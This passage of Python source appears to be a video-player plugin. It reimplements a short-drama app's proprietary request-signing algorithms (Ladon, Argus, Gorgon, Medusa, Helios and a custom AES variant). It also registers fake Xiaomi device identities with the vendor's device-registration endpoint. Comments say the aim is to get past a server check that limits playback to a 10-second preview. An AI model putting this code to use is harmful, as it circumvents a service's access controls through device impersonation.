    _dm_u64le_write(d1, out)
    return bytes(out)


def _dm_ladon_encrypt_raw(md5hex: str, data: bytes) -> bytes:
    ht = _dm_ladon_expand(md5hex)
    pad = 16 - (len(data) % 16)
    src = bytearray(data) + bytes([pad]) * pad
    out = bytearray()
    for i in range(len(src) // 16):
        out.extend(_dm_ladon_block(ht, src, i * 16))
    return bytes(out)


def _dm_ladon_encrypt(ts: int, license_id: int, aid: int, rand4: bytes) -> str:
    data = ("%d-%d-%d" % (ts, license_id, aid)).encode("utf-8")
    keygen = rand4 + str(aid).encode("utf-8")
    enc = _dm_ladon_encrypt_raw(hashlib.md5(keygen).hexdigest(), data)
    return base64.b64encode(rand4 + enc).decode()


def _dm_sign_headers(query: str, body: bytes, device_id: str, install_id: str = "",
                     aid: int = 8662, license_id: int = 1611921764) -> dict:
    ts = int(time.time())
    stub = hashlib.md5(body).hexdigest() if body else ""
    headers = {
        "x-ss-req-ticket": str(ts * 1000),
        "x-khronos": str(ts),
        "x-ladon": _dm_ladon_encrypt(ts, license_id, aid, bytes(random.getrandbits(8) for _ in range(4))),
        "x-argus": _dm_argus_sign(query, stub, ts, aid, license_id, device_id, ""),
    }
    if stub:
        headers["x-ss-stub"] = stub
    return headers


def _hiker_query(params: Mapping[str, Any]) -> str:
    """海阔视界 hgPhxQuery() 的等价实现：原样拼接，不做 URL 编码（resolution 里的 * 保留字面）。"""
    parts = []
    for key, value in params.items():
        parts.append("%s=%s" % (key, value))
    return "&".join(parts)


def _core_sixgod(url: str, params: Mapping[str, Any], devices: Mapping[str, Any], data: Any, header: Mapping[str, Any]) -> tuple[dict[str, str], str]:
    data_type = str(header.get("content-type", header.get("Content-Type", "")))
    xg_rand = random.randint(0, 0xFFFF)
    encrypted_url, url_params = _get_params_encrypturl(url, params, devices)
    khronos = int(time.time())
    encoded_query = _url_encode(url_params)
    values = {
        "khronos": str(khronos),
        "ladon": base64.b64encode(khronos.to_bytes(4, "big")).decode(),
        "argus": base64.b64encode(khronos.to_bytes(4, "little")).decode(),
        "gorgon": _encrypt_gorgon(data, encoded_query, khronos, xg_rand, data_type),
        "helios": _encrypt_helios(khronos, 0),
        "medusa": _gen_medusa(encrypted_url, url_params, devices, data, khronos, data_type),
    }
    signs = {
        "x-ladon": values["ladon"], "x-khronos": values["khronos"],
        "x-argus": values["argus"], "x-gorgon": values["gorgon"],
        "x-helios": values["helios"], "x-medusa": values["medusa"],
    }
    if data:
        signs["x-ss-stub"] = _json_body_md5(data, data_type)
    result_headers = {str(key).lower(): str(value) for key, value in header.items()}
    result_headers.update(signs)
    if devices.get("ua"):
        result_headers["user-agent"] = str(devices["ua"])
    result_headers["x-tt-dt"] = str(devices.get("x_tt_dt", ""))
    return result_headers, encrypted_url

# ------------------------------------------------------------
# 设备凭证: 在线注册 + 本地持久化 + 失效自愈
# 2026-11-17 起取流口会校验 install_id 是否已在服务端注册:
#   随机生成的号 -> 200 空包 -> 只能落到官网 10 秒预告片(表现为「只能看 10 秒」)。
# 官方 device_register 用 JSON 体可以直接拿到一对注册号(无需 ttEncrypt/签名),
# 所以首次或旧随机号会在线换一次注册号, 之后长期复用落盘身份。
# ------------------------------------------------------------
_HG_DEVICE_MEMO: dict[str, str] | None = None


def _hg_device_cache_path() -> str:
    return os.path.join(_hg_cache_dir(), "hg_device.json")


def _hg_register_device() -> tuple[str, str] | None:
    """在线注册一对真实 did/iid; 失败返回 None。"""
    import uuid as _uuid
    try:
        openudid = "".join(random.choice("0123456789abcdef") for _ in range(16))
        header = {
            "display_name": "红果免费短剧", "aid": 8662, "app_version": "7.1.3.32",
            "version_code": 71332, "manifest_version_code": 71332,
            "update_version_code": 71332, "channel": "update_64",
            "package": "com.phoenix.read", "app_language": "zh", "os": "Android",
            "os_version": "16", "os_api": 36, "device_model": "25053RT47C",
            "device_brand": "Redmi", "device_manufacturer": "Xiaomi",
            "cpu_abi": "arm64-v8a", "density_dpi": 520, "display_density": "xxhdpi",
            "resolution": "2772x1280", "language": "zh", "timezone": 8,
            "access": "wifi", "openudid": openudid,
            "clientudid": str(_uuid.uuid4()), "cdid": str(_uuid.uuid4()),
            "region": "CN", "tz_name": "Asia/Shanghai", "tz_offset": 28800,
            "sim_region": "cn", "device_platform": "android",
            "not_request_sender": 0, "is_system_app": 0, "sdk_flavor": "china",
            "rom": "OS2.0", "rom_version": "BP2A.250605.031.A3",
        }
        body = json.dumps({
            "magic_tag": "ss_app_log", "header": header,
            "_gen_time": int(time.time() * 1000),
        }).encode("utf-8")
        query = urlencode({"req_id": str(_uuid.uuid4()), "_rticket": int(time.time() * 1000)})
        resp = requests.post(
            "https://log.snssdk.com/service/2/device_register/?" + query,
            data=body,
            headers={
                "User-Agent": _HIKER_UA,
                "Accept": "application/json",
                "Content-Type": "application/json; charset=utf-8",
            },
            timeout=15,
        )
        if resp.status_code != 200:
            return None
        data = resp.json()
        did = _text(data.get("device_id_str") or data.get("device_id"))
        iid = _text(data.get("install_id_str") or data.get("install_id"))
        if did.isdigit() and iid.isdigit() and did != "0" and iid != "0":
            return did, iid
    except Exception:
        pass
    return None


def _hg_device_load() -> dict[str, Any] | None:
    try:
        with open(_hg_device_cache_path(), "r", encoding="utf-8") as fh:
            data = json.load(fh)
        did = str(data.get(_DID_KEY) or "")
        iid = str(data.get("install_id") or "")
        if did and iid:
            return {_DID_KEY: did, "install_id": iid,
                    "registered": bool(data.get("registered"))}
    except Exception:
        pass
    return None


def _hg_device_save(devid: str, install_id: str, registered: bool = False) -> None:
    try:
        with open(_hg_device_cache_path(), "w", encoding="utf-8") as fh:
            json.dump({_DID_KEY: devid, "install_id": install_id,
                       "registered": bool(registered)}, fh)
    except Exception:
        pass


def _hg_random_device() -> dict[str, str]:
    return {
        _DID_KEY: str(random.randint(10**17, 10**18 - 1)),
        "install_id": str(random.randint(10**17, 10**18 - 1)),
        "registered": False,
    }


def _hg_device_creds() -> dict[str, str]:
    """设备凭证: 已注册的本地身份优先; 没有(或旧随机号)就在线注册一次。"""
    global _HG_DEVICE_MEMO
    if _HG_DEVICE_MEMO:
        return _HG_DEVICE_MEMO
    creds = _hg_device_load()
    if creds is not None and creds.get("registered"):
        _HG_DEVICE_MEMO = creds
        return creds
    pair = _hg_register_device()
    if pair is not None:
        creds = {_DID_KEY: pair[0], "install_id": pair[1], "registered": True}
    else:
        creds = _hg_random_device()
    _hg_device_save(creds[_DID_KEY], creds["install_id"], creds["registered"])
    _HG_DEVICE_MEMO = creds
    return creds


def _hg_device_reset() -> dict[str, str]:
    """换新凭证(自愈用): 优先在线注册, 注册失败才退回随机号。"""
    global _HG_DEVICE_MEMO
    _HG_DEVICE_MEMO = None
    pair = _hg_register_device()
    if pair is not None:
        creds = {_DID_KEY: pair[0], "install_id": pair[1], "registered": True}
    else:
        creds = _hg_random_device()
    _hg_device_save(creds[_DID_KEY], creds["install_id"], creds["registered"])
    _HG_DEVICE_MEMO = creds
    return creds


def _device_config(config: Mapping[str, Any]) -> dict[str, str]:
    devid = _text(config.get(_DID_KEY))
    install_id = _text(config.get("install_id"))
    if not devid or not install_id:
        auto = _hg_device_creds()
        devid = devid or auto[_DID_KEY]
        install_id = install_id or auto["install_id"]
    return {
        _DID_KEY: devid, "iid": install_id, "install_id": install_id,
        "device_brand": "Redmi", "device_model": "25053RT47C", "device_type": "25053RT47C",
        "device_manufacturer": "Xiaomi", "os_version": "16", "version_name": "7.4.2.32",
        "x_tt_dt": _text(config.get("x_tt_dt")),
        "sec_device_token": _text(config.get("sec_device_token")),
        "device_sec_device_token": _text(config.get("device_sec_device_token")),
        "ua": APP_UA,
    }



# ===== 2026-11-23 起上游新取流形态：v5 签名 + preload 接口（独立注入，未改原逻辑）=====
# ---------- from _std_aes.py ----------
# -*- coding: utf-8 -*-
"""标准 AES-128 纯 Python 实现（仅加密），供 ttEncrypt 无第三方库兜底。
算法与主文件已验证的 _PureAES128 一致（扁平 16 字节状态）。"""
_p114__v5_SBOX = (
    99,124,119,123,242,107,111,197,48,1,103,43,254,215,171,118,202,130,201,125,250,89,71,240,
    173,212,162,175,156,164,114,192,183,253,147,38,54,63,247,204,52,165,229,241,113,216,49,21,
    4,199,35,195,24,150,5,154,7,18,128,226,235,39,178,117,9,131,44,26,27,110,90,160,82,59,214,
    179,41,227,47,132,83,209,0,237,32,252,177,91,106,203,190,57,74,76,88,207,208,239,170,251,67,
    77,51,133,69,249,2,127,80,60,159,168,81,163,64,143,146,157,56,245,188,182,218,33,16,255,243,
    210,205,12,19,236,95,151,68,23,196,167,126,61,100,93,25,115,96,129,79,220,34,42,144,136,70,
    238,184,20,222,94,11,219,224,50,58,10,73,6,36,92,194,211,172,98,145,149,228,121,231,200,55,
    109,141,213,78,169,108,86,244,234,101,122,174,8,186,120,37,46,28,166,180,198,232,221,116,31,
    75,189,139,138,112,62,181,102,72,3,246,14,97,53,87,185,134,193,29,158,225,248,152,17,105,
    217,142,148,155,30,135,233,206,85,40,223,140,161,137,13,191,230,66,104,65,153,45,15,176,84,
    187,22)
_p114__v5_RCON = (0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1B, 0x36)
# ShiftRows 置换（与主文件一致）
_p114__v5__SHIFT = (0, 5, 10, 15, 4, 9, 14, 3, 8, 13, 2, 7, 12, 1, 6, 11)


def _p114__v5__expand_key(key):
    w = list(key)
    for i in range(4, 44):
        t0, t1, t2, t3 = w[-4], w[-3], w[-2], w[-1]
        if i % 4 == 0:
            t0, t1, t2, t3 = _p114__v5_SBOX[t1], _p114__v5_SBOX[t2], _p114__v5_SBOX[t3], _p114__v5_SBOX[t0]
            t0 ^= _p114__v5_RCON[i // 4]
        base = (i - 4) * 4
        w.extend((w[base] ^ t0, w[base + 1] ^ t1, w[base + 2] ^ t2, w[base + 3] ^ t3))
    return w


def _p114__v5__xtime(a):
    return ((a << 1) ^ 0x1B) & 0xFF if a & 0x80 else (a << 1) & 0xFF


def _p114__v5_encrypt_block(rk, block):
    s = list(block)
    for i in range(16):
        s[i] ^= rk[i]
    for rnd in range(1, 10):
        s = [_p114__v5_SBOX[b] for b in s]
        s = [s[i] for i in _p114__v5__SHIFT]
        for c in range(4):
            i = c * 4
            a, b, cc, d = s[i], s[i + 1], s[i + 2], s[i + 3]
            t = a ^ b ^ cc ^ d
            u = a
            a ^= t ^ _p114__v5__xtime(a ^ b)
            b ^= t ^ _p114__v5__xtime(b ^ cc)
            cc ^= t ^ _p114__v5__xtime(cc ^ d)
            d ^= t ^ _p114__v5__xtime(d ^ u)
            s[i], s[i + 1], s[i + 2], s[i + 3] = a, b, cc, d
        off = rnd * 16
        for i in range(16):
            s[i] ^= rk[off + i]
    s = [_p114__v5_SBOX[b] for b in s]
    s = [s[i] for i in _p114__v5__SHIFT]
    for i in range(16):
        s[i] ^= rk[160 + i]
    return bytes(s)


def _p114__v5_std_aes_cbc_encrypt(key, iv, data):
    assert len(data) % 16 == 0 and len(key) == 16 and len(iv) == 16
    rk = _p114__v5__expand_key(key)
    prev = iv
    out = bytearray()
    for at in range(0, len(data), 16):
        block = bytes(x ^ y for x, y in zip(data[at:at + 16], prev))
        prev = _p114__v5_encrypt_block(rk, block)
        out.extend(prev)
    return bytes(out)


# ---------- from v5sign.py ----------
# -*- coding: utf-8 -*-
"""红果 v5 播放签名（Android v04.10.03 Medusa/Helios/Khronos）纯 Python 移植。

逐字节对齐 hongguo-web-main/server/src/core/pure-sign.js 的 v5 链路：
  hashF13v5 -> medusaV5(AesV3/V5_SBOX) + heliosV5 + branchV5 -> signPlaybackV5

无第三方依赖：SM3 用 SM3 类兜底，AES 变体 AesV3 用纯 Python 实现。
"""

_p114__v5_U32 = 0xFFFFFFFF
_p114__v5_U64 = (1 << 64) - 1
_p114__v5_M64 = _p114__v5_U64


# ---------------- 32 位运算（对齐 JS `|0` / `>>>`） ----------------
def _p114__v5_u32(x):
    return int(x) & _p114__v5_U32


def _p114__v5_i32(x):
    x = int(x) & _p114__v5_U32
    return x - (1 << 32) if x & 0x80000000 else x


def _p114__v5_rotl(x, n):
    x = _p114__v5_u32(x); k = n & 31
    return _p114__v5_u32((x << k) | (x >> ((32 - k) & 31)))


def _p114__v5_ror(x, n):
    x = _p114__v5_u32(x); k = n & 31
    return _p114__v5_u32((x >> k) | (x << ((32 - k) & 31)))


def _p114__v5_rotl8(x):
    return ((x << 4) | (x >> 4)) & 0xFF


def _p114__v5_rotl8_3(x):
    return ((x << 3) | (x >> 5)) & 0xFF


def _p114__v5_le32(v):
    return struct.pack("<I", _p114__v5_u32(v))


def _p114__v5_be32(v):
    return struct.pack(">I", _p114__v5_u32(v))


def _p114__v5_read_le32(b, off):
    return _p114__v5_i32(int.from_bytes(b[off:off + 4], "little"))


def _p114__v5_read_be32(b, off):
    return _p114__v5_i32(int.from_bytes(b[off:off + 4], "big"))


def _p114__v5_put_be32(buf, off, v):
    buf[off:off + 4] = _p114__v5_be32(v)


def _p114__v5_rotr64(x, n):
    v = int(x) & _p114__v5_M64
    k = n & 63
    if k == 0:
        return v
    return ((v >> k) | (v << (64 - k))) & _p114__v5_M64


def _p114__v5_xor_bytes(a, b):
    bl = len(b)
    return bytes(x ^ b[i % bl] for i, x in enumerate(a))


def _p114__v5_md5(data):
    return hashlib.md5(data).digest()


# ---------------- SM3（纯 Python，TVBox 无 hashlib.sm3） ----------------
def _p114__v5__sm3_rotl(x, k):
    k &= 31
    x &= _p114__v5_U32
    if k == 0:
        return x
    return ((x << k) | (x >> (32 - k))) & _p114__v5_U32


class _p114__v5__SM3Impl:
    _IV = [0x7380166F, 0x4914B2B9, 0x172442D7, 0xDA8A0600,
           0xA96F30BC, 0x163138AA, 0xE38DEE4D, 0xB0FB0E4E]

    def __init__(self, data: bytes):
        h = list(self._IV)
        n = len(data)
        bitlen = n * 8
        msg = bytearray(data)
        msg.append(0x80)
        while len(msg) % 64 != 56:
            msg.append(0)
        msg += bitlen.to_bytes(8, "big")
        for off in range(0, len(msg), 64):
            w = [int.from_bytes(msg[off + i * 4:off + i * 4 + 4], "big") for i in range(16)]
            for j in range(16, 68):
                x = w[j - 16] ^ w[j - 9] ^ _p114__v5__sm3_rotl(w[j - 3], 15)
                w.append(_p114__v5_u32(x ^ _p114__v5__sm3_rotl(x, 15) ^ _p114__v5__sm3_rotl(x, 23)
                             ^ _p114__v5__sm3_rotl(w[j - 13], 7) ^ w[j - 6]))
            w1 = [w[j] ^ w[j + 4] for j in range(64)]
            a, b, c, d, e, f, g, hh = h
            for j in range(64):
                tj = 0x79CC4519 if j < 16 else 0x7A879D8A
                ss1 = _p114__v5__sm3_rotl(_p114__v5_u32(_p114__v5__sm3_rotl(a, 12) + e + _p114__v5__sm3_rotl(tj, j)), 7)
                ss2 = ss1 ^ _p114__v5__sm3_rotl(a, 12)
                if j < 16:
                    ff = a ^ b ^ c
                    gg = e ^ f ^ g
                else:
                    ff = (a & b) | (a & c) | (b & c)
                    gg = (e & f) | ((~e & _p114__v5_U32) & g)
                tt1 = _p114__v5_u32(ff + d + ss2 + w1[j])
                tt2 = _p114__v5_u32(gg + hh + ss1 + w[j])
                d, c, b, a = c, _p114__v5__sm3_rotl(b, 9), a, tt1
                hh, g, f, e = g, _p114__v5__sm3_rotl(f, 19), e, _p114__v5_u32(tt2 ^ _p114__v5__sm3_rotl(tt2, 9) ^ _p114__v5__sm3_rotl(tt2, 17))
            h = [_p114__v5_u32(x ^ y) for x, y in zip(h, [a, b, c, d, e, f, g, hh])]
        self._h = b"".join(x.to_bytes(4, "big") for x in h)

    def digest(self):
        return self._h


def _p114__v5_sm3(data: bytes) -> bytes:
    try:
        return hashlib.new("sm3", data).digest()
    except Exception:
        return _p114__v5__SM3Impl(data).digest()


# ---------------- protobuf 手写编码 ----------------
def _p114__v5_varint(value):
    n = int(value)
    out = bytearray()
    while n > 127:
        out.append((n & 127) | 128)
        n >>= 7
    out.append(n)
    return bytes(out)


def _p114__v5_zigzag(value):
    value = int(value)
    return (-value * 2 - 1) if value < 0 else value * 2


def _p114__v5_proto_field(tag, value, typ):
    if value is None:
        return b""
    if typ == "string" and value == "":
        return b""
    if typ in ("bytes", "message"):
        body = bytes(value)
        head = _p114__v5_varint((tag << 3) | 2) + _p114__v5_varint(len(body))
    elif typ == "string":
        body = str(value).encode("utf-8")
        head = _p114__v5_varint((tag << 3) | 2) + _p114__v5_varint(len(body))
    elif typ == "float":
        body = struct.pack("<f", float(value))
        head = _p114__v5_varint((tag << 3) | 5)
    else:
        v = int(value)
        head = _p114__v5_varint(tag << 3)
        body = _p114__v5_varint(_p114__v5_zigzag(v) if typ == "sint" else v)
    return head + body


def _p114__v5_proto(fields):
    return b"".join(
        _p114__v5_proto_field(f[0], f[1], str(f[2]) if len(f) > 2 else "string")
        for f in fields)


# ---------------- hashF13 家族 ----------------
_p114__v5_HASH_TABLE = [
    0xebb64faf, 0x07aadcc2, 0xcf3187bf, 0xe01138ff, 0x6d0bfcff, 0x5a30a3be, 0xb41ad638, 0x34180eb8,
    0xf233eb6f, 0xb1a584cc, 0xccc30dc7, 0x47d1db51, 0xd55653de, 0x70a84fa1, 0x57473c12, 0xf76f0288,
    0x2c077f0a, 0xda0dcad0, 0xfbb86f6c, 0xfdc4cf00, 0x688a020d, 0xe676c6a6, 0x8cd6338b, 0x1a3c8d0e,
    0xcce8b06b, 0x6ad0ed0b, 0xa0522717, 0xdc71ac83, 0x2285db71, 0xd5b4dda6, 0x736f8650, 0x6560306c,
    0x617ce2a6, 0xe423417e, 0x0a40e143, 0x544e4032, 0x88dffb2a, 0x716c1ae0, 0x4c467a88, 0x05b23bb3,
    0xe1d0b866, 0xbaa3dcb8, 0xae3374d3, 0xc3381a50, 0x1702f75b, 0xfe6da368, 0xf0b4cf48, 0x4e0ffbb8,
    0x72aad10d, 0x26c53a3d, 0xf2bce0f6, 0xb4557581, 0x4a257fdd, 0x8c3182a2, 0xab0b3b86, 0x3d5dfb14,
    0x4f103634, 0xd37b52d7, 0x444eff16, 0xeb0a33d1, 0x6ca86f6e, 0x0284ba7, 0x08387cfa, 0x5fb37586,
]


def _p114__v5_get_iv(iv, data):
    value = _p114__v5_i32(iv)
    for i, d0 in enumerate(data):
        d = d0 & 0xFF
        if (i & 1) == 0:
            value = _p114__v5_i32((_p114__v5_u32(value) >> 4) ^ _p114__v5_u32(value) ^ (value << 6) ^ d)
        else:
            value = _p114__v5_i32(~((_p114__v5_u32(value) >> 7) ^ _p114__v5_u32(value) ^ (d | (value << 12))))
    return value


def _p114__v5_sum_md5(data):
    check = 0x20220420
    for i in range(12):
        temp = ((check >> 3) ^ check) if (i & 1) == 0 else ((check >> 5) ^ check)
        if (i & 1) == 0:
            check = (data[i] & 0xFF) ^ (check << 7)
        else:
            check = (data[i] & 0xFF) | (check << 11)
            check = ~check
        check = (check ^ temp) & _p114__v5_U32
    return _p114__v5_u32(_p114__v5_u32(check | 4) ^ 0x1000000)


def _p114__v5_hash_f13v5(query_sm3: bytes, body_md5: bytes, ts_bytes: bytes, khronos: int) -> bytes:
    iv_v1 = _p114__v5_i32(0x9D4A97C2)
    count_v1 = (iv_v1 + khronos + 1) & 255
    count_v2 = _p114__v5_i32(iv_v1 + khronos)
    tt = [_p114__v5_ror(x, count_v1) for x in _p114__v5_HASH_TABLE]
    n0 = (count_v2 + 2) & 7
    seed = [0xFA, 0x45, 0x61, 0xD7]
    pad = bytes(((s | (s << 8)) >> n0) & 255 for s in seed)
    data = query_sm3 + body_md5 + ts_bytes + pad + bytes.fromhex("00000000000001a0")

    di = [0] * ((len(data) // 4) + 112 + 16)
    di_len = 0
    for i in range(0, len(data) - 3, 4):
        di[di_len] = _p114__v5_read_be32(data, i)
        di_len += 1
    di0 = di[0]
    for i in range(112):
        di1 = di[i + 1]
        di14 = di[i + 14]
        r1 = _p114__v5_rotl(di1, 14) ^ _p114__v5_rotl(di1, 25) ^ (_p114__v5_u32(di1) >> 3)
        r2 = _p114__v5_rotl(di14, 13) ^ _p114__v5_rotl(di14, 15) ^ (_p114__v5_u32(di14) >> 10)
        di[di_len] = _p114__v5_i32(di0 + di[i + 9] + r1 + r2)
        di_len += 1
        di0 = di1

    init_raw = [0x7ABA4FC8, 0x67166507, 0x6403FA00, 0x340F512F,
                984304912, 3005047866, 2874125293, 2152413264]
    init = [_p114__v5_ror(x, count_v2 & 31) for x in init_raw]
    chosen = [96, 1, 3, 4, 0, 6, 5, 2, 0, 7, 7]
    d = list(init)
    for i in range(chosen[0]):
        base = _p114__v5_i32(iv_v1 + i)
        n0v = di[base & 127]
        n1 = ((d[chosen[3]] ^ d[chosen[4]]) & d[chosen[1]]) ^ d[chosen[3]]
        n2 = _p114__v5_rotl(d[chosen[1]], 26) ^ _p114__v5_rotl(d[chosen[1]], 21) ^ _p114__v5_rotl(d[chosen[1]], 7)
        n4 = _p114__v5_i32(n0v + n1 + n2 + tt[base & 63] + d[chosen[5]])
        n5 = _p114__v5_rotl(d[chosen[2]], 30) ^ _p114__v5_rotl(d[chosen[2]], 19) ^ _p114__v5_rotl(d[chosen[2]], 10)
        n6 = (d[chosen[2]] & d[chosen[6]]) | ((d[chosen[2]] | d[chosen[6]]) & d[chosen[7]])
        n7 = _p114__v5_i32(n5 + n6)
        old = d[chosen[9]]
        last = d[-1]
        for k in range(len(d) - 1, 0, -1):
            d[k] = d[k - 1]
        d[0] = last
        d[chosen[10]] = _p114__v5_i32(n7 + n4)
        d[chosen[8]] = _p114__v5_i32(old + n4)
    ret = bytearray(32)
    for i in range(8):
        _p114__v5_put_be32(ret, i * 4, _p114__v5_i32(d[i] + init[i]))
    for i in range(16):
        ret[i] ^= ret[i + 16]
    return bytes(ret[:16]) + _p114__v5_le32(_p114__v5_u32(_p114__v5_sum_md5(bytes(ret[:16])) | 0x20))


# ---------------- AesV3（v5 自定义 S 盒 AES 变体） ----------------
_p114__v5_V5_SBOX_HEX = (
    '53290fe9e51f316f90f74a7e034d367784ab49237cd0135cdc632c322fd3be0e'
    '2624a417ecd9151a7ff64f60730a87f9445ec6ada2f865d22b696c4188f24c0d'
    'f37b75510b939f6bc2fe6883e68bc8c722181ba0bdb08c9871b50c9a16b46ee'
    'a8eed20ba4b8a14e0fcf1468dbbef05a93e5a9d7dcf06898635c1fd99f5de287a'
    '80c594daaab19b6279fbd75070cb52eb2555c456e39e7839853874e2f0013ac0'
    'b64742d8ca10e4b79c955de8b843ce4ed464a6a72ed508091c92e7b3eedd1e1d'
    'd12afac321618fa3d65f9167c982f43d66a53c6a1997585b346dbf9672ff37cd'
    'bc073b2dae11453304df00815476b2a13fccdb30b957a8acafe1274002485912'
    '38922563e36406d37a24100b7902a028044e218453c2a399199c9d13dc40c55b'
    'a67e502273850ebdc1a2e2188b8f2d9e3cb909b8c46a2a9f4a6dd93007eafa65'
    'b7b3a881aa908cc74f0ad76bbbb58617c37012ca05a469fd44e62eecf1e4272c'
    'e860c0ae5eadf99b20d8f0234174006f3f110d7657d01645d4eff8f71471cbfe'
    '1cb2f52648727bf3c9de55153e031b4d61757db63dbf7782eeafe9018a889136'
    '2fb14759ac32bab03b349aeb5a377c5156be4c8dfbe13a684bda39cf836697c8'
    '94545fe0f2491acea9fc6252f4ff1e0fe72bd2df6e67a7f635e5bcc6d1a5dd95'
    '1d89960887a18eb40c785cdb1f80ed42299333ab98cdd67f316cd54346585dcc'
    'd759fb722789b08807cc0fda293f7e5e1819bb0353517020b31d3d00374952be'
    'a2c421e862040a9ec892a05b266b7a0d0cc316f483b81af39715657ffe32ad8d'
    'e0c13077646035236ee5363e5f900e9a7cf850a81cd9960b6df73317226f99ea'
    'a6fff15cec34acb98246639b918ab2851466a7cdfc4ad1b52c2ae95a58d3734e'
    '47ddd5b7560193f644ef9c408b7dee39b4d6aabf4de761e3252d4c7ba3843187'
    '745d55e6a5db05d42b45caed43c0c5d0b64bfa9d94a4a9d8f2f0e1a108dcfd28'
    '8fd2bc1fc7bd675412138169cb09249875ba3b68cfb11180afae104fc9789571'
    'c6dfce02413886796ae21e3c488cc21b9f423a066c2eabf98e2fdeeb5776e4f5'
    'd09a515ba58cbbab3e37b09fd4f6d9244df80512e84cd7956be301cf64f1429d'
    '58577cc241f3a2c655144f81aaf95a4e108da894b38970561ae9002619fbbac9'
    '1fa922ed202bfc62cb08e0de2a7f3631435f8b47c8a3c563b4db4071ce74c46d'
    'a6fa696a9e282d1e825d663b93bfd56c48dce1884bb10fccea063929f746443f'
    'd830a4232e53da21a1f2d1bdfebc3a02c10a1b8ad31d04fd616590d272ac737e'
    '98eb33af60528716bee78ec0ee8699031177277d9cff32542c67caf5f4459168'
    '1335ae0e178f3409a7803db83892dde5b9b7f0c750e24aef077badd678a09b85'
    '0b84ec1597e4963cb5e675df1c0d6fb618496ecd76c35c798325590c2fb27a5e')
_p114__v5_V5_SBOX = bytes.fromhex(_p114__v5_V5_SBOX_HEX)


def _p114__v5__aes_src(data, idx):
    return (data[idx] & 0xFF) if idx < len(data) else 0


def _p114__v5__aes_put(out, idx, value):
    if 0 <= idx < len(out):
        out[idx] = value & 0xFF


def _p114__v5__aes_xt(x):
    return ((x << 1) ^ (0x1B if (x & 128) else 0)) & 0xFF


def _p114__v5__aes_mix(rows):
    for i in range(4):
        t = rows[0][i] ^ rows[1][i] ^ rows[2][i] ^ rows[3][i]
        u = rows[0][i]
        rows[0][i] ^= t ^ _p114__v5__aes_xt(rows[0][i] ^ rows[1][i])
        rows[1][i] ^= t ^ _p114__v5__aes_xt(rows[1][i] ^ rows[2][i])
        rows[2][i] ^= t ^ _p114__v5__aes_xt(rows[2][i] ^ rows[3][i])
        rows[3][i] ^= t ^ _p114__v5__aes_xt(rows[3][i] ^ u)


class _p114__v5_AesV3:
    CON2_TABLE = [[2, 0, 3, 1], [1, 3, 2, 0], [3, 2, 1, 0], [2, 3, 1, 0]]
    ORDER_TABLE = [
        [0, 9, 14, 15, 4, 13, 2, 7, 8, 1, 6, 3, 12, 5, 10, 11],
        [0, 9, 14, 11, 4, 13, 2, 3, 8, 1, 6, 15, 12, 5, 10, 7],
        [0, 9, 14, 3, 4, 13, 2, 15, 8, 1, 6, 11, 12, 5, 10, 7],
        [0, 9, 14, 15, 4, 13, 2, 3, 8, 1, 6, 11, 12, 5, 10, 7],
    ]
    WIRE = [6, 5, 3, 4, 2, 7, 1, 0]
    COMPACT = [1, 7, 3, 6, 2, 0, 4, 5]
    INIT = [0xBBB5DE72, 0xD4638D5B, 0x92A5F73B, 0x89F8A1C9]

    def __init__(self, key: bytes, khronos: int):
        self.word_size = khronos & 3
        ws = self.word_size
        self.box = _p114__v5_V5_SBOX[ws * 256:(ws + 1) * 256]
        self.con2 = self.CON2_TABLE[ws]
        self.order = self.ORDER_TABLE[ws]
        init = self.INIT[ws]
        initial = _p114__v5_le32(init) * 4
        mk = _p114__v5_xor_bytes(initial, key)
        expanded = bytearray(mk + bytes(32))
        rounds = 8
        for i in range(4, 12):
            at = 4 * (i - 1)
            a = expanded[at] & 0xFF
            b = expanded[at + 1] & 0xFF
            c = expanded[at + 2] & 0xFF
            d = expanded[at + 3] & 0xFF
            if (i & 3) == 0:
                t = ((init >> (rounds & 24)) ^ self.box[b]) & 255
                b = self.box[c]
                c = self.box[d]
                d = self.box[a]
                a = t
            rounds += 2
            expanded[at + 4] = a ^ (expanded[at - 12] & 0xFF)
            expanded[at + 5] = b ^ (expanded[at - 11] & 0xFF)
            expanded[at + 6] = c ^ (expanded[at - 10] & 0xFF)
            expanded[at + 7] = d ^ (expanded[at - 9] & 0xFF)
        self.keys = [[expanded[i * 4 + j] & 0xFF for j in range(4)] for i in range(12)]

    def _add(self, rows, key):
        for i in range(4):
            for j in range(4):
                rows[i][j] ^= key[i][j]

    def _add_con(self, rows, ks):
        for i in range(4):
            for j in range(4):
                rows[i][j] ^= ks[i][self.con2[j]]

    def _sub(self, rows):
        for i in range(4):
            for j in range(4):
                rows[i][j] = self.box[rows[i][j]] & 0xFF
        old = [r[:] for r in rows]
        for i in range(4):
            rows[i] = old[self.con2[i]]

    def _shift(self, rows):
        flat = bytes(rows[i][j] & 0xFF for i in range(4) for j in range(4))
        for i in range(16):
            rows[i // 4][i % 4] = flat[self.order[i]] & 0xFF

    def _shift_con(self, rows):
        old = [r[:] for r in rows]
        for i in range(4):
            for j in range(4):
                rows[i][j] = old[i][self.con2[j]]

    def _sub_keys(self, frm):
        return [self.keys[frm + i][:4] for i in range(4)]

    def _block(self, value):
        rows = [[value[i * 4 + j] & 0xFF for j in range(4)] for i in range(4)]
        self._add_con(rows, self._sub_keys(0))
        for i in range(1, 3):
            self._sub(rows)
            self._shift(rows)
            if i == 1:
                self._shift_con(rows)
                _p114__v5__aes_mix(rows)
            self._add_con(rows, self._sub_keys(i * 4))
        self._add(rows, self._sub_keys(4))
        return bytes(rows[i][j] & 0xFF for i in range(4) for j in range(4))

    def encrypt(self, data: bytes, iv: bytes) -> bytes:
        wire, compact = self.WIRE, self.COMPACT
        plaintext = bytearray(32)
        for i in range(31):
            at = i * 8
            acc = 0
            for j in range(8):
                acc |= (((_p114__v5__aes_src(data, at + j) >> wire[j]) & 1) << compact[j])
            plaintext[i] = acc & 0xFF
        plaintext[31] = 1
        blocks = []
        previous = bytes(iv)
        for i in range(0, len(plaintext), 16):
            value = self._block(_p114__v5_xor_bytes(bytes(plaintext[i:i + 16]), previous))
            blocks.append(value)
            previous = value
        key = b"".join(blocks)
        out = bytearray(data)
        for i in range(31):
            at = i * 8
            k = key[i] & 0xFF
            for j in range(8):
                bit = wire[j]
                mask = (1 << bit) & 0xFF
                _p114__v5__aes_put(out, at + j,
                         (_p114__v5__aes_src(out, at + j) & ((~mask) & 0xFF))
                         | (((k >> compact[j]) & 1) << bit))
